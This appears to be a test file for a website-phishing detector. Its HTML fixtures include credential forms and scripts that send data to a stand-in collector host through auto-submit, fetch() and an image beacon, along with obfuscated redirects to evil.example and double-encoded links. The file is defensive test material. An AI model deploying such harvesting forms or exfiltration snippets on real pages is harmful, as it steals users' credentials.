"""W22 generalized website detection tests (dev fixtures only)."""

from __future__ import annotations

from app.domain.checks import CheckKind, CheckRequest
from app.domain.taxonomy import ThreatCategory as C
from app.services.deep_analysis import apply_job_result
from app.services.risk_core import evaluate_risk_core
from app.worker import website_intel as wi


def _apply(url: str, html: str, chain: list | None = None):
    base = evaluate_risk_core(CheckRequest(kind=CheckKind.LINK, url=url))
    if base.pending_jobs:
        base = base.model_copy(update={"pending_jobs": []})
    site = wi.analyze_website(url, url, html, chain or [])
    result = {
        "valid": True,
        "ok": True,
        "final_url": url,
        "status_code": 200,
        "redirect_count": 0,
        "redirect_chain": chain or [],
        "used_http": url.startswith("http://"),
        "ip_literal": False,
        "punycode": False,
        "has_password_form": site["credential_fields"] > 0,
        "website_intel": site,
    }
    return apply_job_result(base, result), site


def _p(title: str, body: str, head: str = "") -> str:
    return f"<html><head><title>{title}</title>{head}</head><body>{body}</body></html>"


def test_brandless_opaque_host_credential_form_is_flagged() -> None:
    html = _p(
        "Iniciar sesión",
        '<form action="/login"><input type="email" name="email"><input type="password" name="password"><button>Siguiente</button></form><p>Correo electrónico y contraseña</p>',
    )
    rec, site = _apply("https://casowsid9302.com/", html)
    assert "credential_harvesting" in site["signals"] and rec.risk_band.value in {
        "suspicious",
        "high",
    }
    assert C.CREDENTIAL_HARVESTING in {c.category for c in rec.threat_classifications}


def test_ordinary_branded_domain_login_is_not_flagged() -> None:
    html = _p(
        "Northwind Logistics Portal",
        '<form action="/session"><input type="email" name="email"><input type="password" name="password"><button>Sign in</button></form><p>Email Password Sign in</p>',
    )
    rec, site = _apply("https://portal.northwind-logistics.com/login", html)
    assert rec.risk_band.value == "low" and "credential_harvesting" not in site["signals"]


def test_mailto_credential_form_action_is_risky() -> None:
    html = _p(
        "Verify your account",
        '<form action="mailto:drop@collector.example" method="post"><input type="email" name="email"><input type="password" name="password"></form>',
    )
    rec, site = _apply("https://ordinary-site.example/verify", html)
    assert site["credential_fields"] == 1 and rec.risk_band.value in {"suspicious", "high"}
    assert any(f["code"] == "website_form_action_mismatch" for f in site["findings"])


def test_external_base_href_changes_relative_form_destination() -> None:
    html = _p(
        "Secure account",
        '<base href="https://collector.example/gate/"><form action="submit"><input type="password" name="password"></form>',
        '<base href="https://collector.example/gate/">',
    )
    rec, site = _apply("https://brand-lookalike.example/account", html)
    assert any(f["external_host"] and f["credential_fields"] for f in site["forms"])
    assert any(f["code"] == "website_form_action_mismatch" for f in site["findings"])


def test_title_org_mismatch_with_password_form_is_context() -> None:
    html = _p(
        "Pair Networks Account Control Center",
        '<form action="/login"><input type="text" name="username"><input type="password" name="password"></form><p>Login Username Password</p>',
    )
    rec, site = _apply("https://autoconfig.sp-ms.com/", html)
    assert "credential_harvesting" in site["signals"]


def test_obfuscated_js_redirect_is_contextual_behavior_anchor() -> None:
    html = _p(
        "Loading",
        '<p>Please wait</p><script>document.location=atob("aHR0cHM6Ly9ldmlsLmV4YW1wbGUvbGFuZGluZw==");</script>',
    )
    rec, site = _apply("https://plain-shell.example/out", html)
    assert site["behaviors"]["js_obfuscated_redirect"] is True and rec.risk_band.value in {
        "suspicious",
        "high",
    }


def test_hex_escaped_js_redirect_is_decoded() -> None:
    html = _p(
        "Continue",
        '<p>Continue</p><script>location.href="\\x68\\x74\\x74\\x70\\x73\\x3a\\x2f\\x2fclaim.example\\x2fgift";</script>',
    )
    rec, site = _apply("https://plain-shell.example/continue", html)
    assert site["behaviors"]["js_redirect"] is True and rec.risk_band.value in {
        "suspicious",
        "high",
    }


def test_double_encoded_nested_link_is_flagged_but_plain_tracking_is_not() -> None:
    bad = _p(
        "Continue",
        '<a href="https://relay.example/out?url=https%253A%252F%252Fclaim.example%252Fgift">Continue</a>',
    )
    rec, site = _apply("https://relay.example/out", bad)
    assert site["behaviors"]["double_encoded_link"] is True and rec.risk_band.value in {
        "suspicious",
        "high",
    }
    good = _p(
        "Shop",
        '<a href="https://relay.example/out?url=https%3A%2F%2Fshop.example%2Fproduct%3Fref%3D1">View product</a>',
    )
    rec2, site2 = _apply("https://relay.example/out", good)
    assert rec2.risk_band.value == "low"


def test_url_and_redirect_chain_decode_obfuscated_hops() -> None:
    from app.domain.decisions import ReasonCode
    from app.services.url_intel import analyze_url, assess_redirect_chain

    u = analyze_url("https://relay.example/go?url=https%253A%252F%252Fclaim.example%252Flogin")
    assert any(
        h[0] is ReasonCode.DECEPTIVE_URL_STRUCTURE and "double_encoded" in h[4] for h in u.hits
    )
    chain = [
        {
            "url": "https://a.example/start?next=https%253A%252F%252Fb.example",
            "host": "a.example",
            "scheme": "https",
        },
        {"url": "http://b.example/login", "host": "b.example", "scheme": "http"},
    ]
    _, hits, _ = assess_redirect_chain(chain)
    refs = {h[4] for h in hits}
    assert {"redirect:obfuscated_hop", "redirect:scheme_downgrade"} <= refs


def test_replay_proxy_blocks_external_hosts_and_form_posts() -> None:
    import urllib.error
    import urllib.request

    from app.worker.browser_worker import start_replay_server

    server, port, authority, stats, _lock = start_replay_server(
        b"<html><body>fixture</body></html>"
    )
    try:
        assert urllib.request.urlopen(f"http://{authority}/", timeout=3).status == 200  # noqa: S310
        post = urllib.request.Request(f"http://{authority}/", data=b"email=a@b.c", method="POST")
        try:
            urllib.request.urlopen(post, timeout=3)  # noqa: S310
            raise AssertionError("POST must be blocked")
        except urllib.error.HTTPError as exc:
            assert exc.code == 403 and b"form submission blocked" in exc.read()
        ext = urllib.request.Request(f"http://{authority}/", headers={"Host": "collector.example"})
        try:
            urllib.request.urlopen(ext, timeout=3)  # noqa: S310
            raise AssertionError("external Host must be blocked")
        except urllib.error.HTTPError as exc:
            assert exc.code == 403 and b"blocked by egress policy" in exc.read()
    finally:
        server.shutdown()
        server.server_close()


def test_dynamic_browser_blocks_auto_submit_and_fetch_and_disposes_profile() -> None:
    import pytest

    from app.worker.browser_worker import analyze_dynamic, find_browser

    if find_browser() is None:
        pytest.skip("browser executable unavailable")
    html = _p(
        "Trap",
        '<form id="f" action="https://collector.example/steal" method="post"><input name="password" type="password"></form><script>document.getElementById("f").submit(); fetch("https://collector.example/api",{method:"POST",body:"x"}).catch(()=>{}); var i=new Image(); i.src="https://collector.example/p.gif";</script>',
    )
    res = analyze_dynamic("https://trap-73910.example/login", html, timeout_s=8.0)
    if res.get("status") != "rendered":
        pytest.skip(f"browser unavailable: {res.get('error')}")
    assert res["status"] == "rendered" and res["profile_disposed"] is True
    assert res["egress_blocked"] >= 1 and res["egress_allowed"] >= 1


def test_w22_locked_digest_is_frozen() -> None:
    import hashlib
    import json
    from pathlib import Path

    root = Path(__file__).resolve().parents[2]
    base = root / "corpus" / "w22"
    rows = [
        json.loads(x)
        for x in (base / "locked" / "websites.jsonl").read_text(encoding="utf-8").splitlines()
        if x.strip()
    ]
    lock = json.loads((base / "locked_eval.sha256.json").read_text(encoding="utf-8"))
    canon = [json.dumps(r, sort_keys=True, separators=(",", ":")) for r in rows]
    digest = hashlib.sha256("\n".join(canon).encode("utf-8")).hexdigest()
    assert (
        digest
        == lock["locked_digest"]
        == "e586ea658c65d26754d6c9c564cdb7ddf758060ac312b4c6c20bd9080f1be46a"
    )
    assert len(rows) == 190 and lock["frozen_before_scoring"] is True
    assert {
        r["item_id"]: hashlib.sha256(c.encode()).hexdigest()
        for r, c in zip(rows, canon, strict=False)
    } == lock["items"]
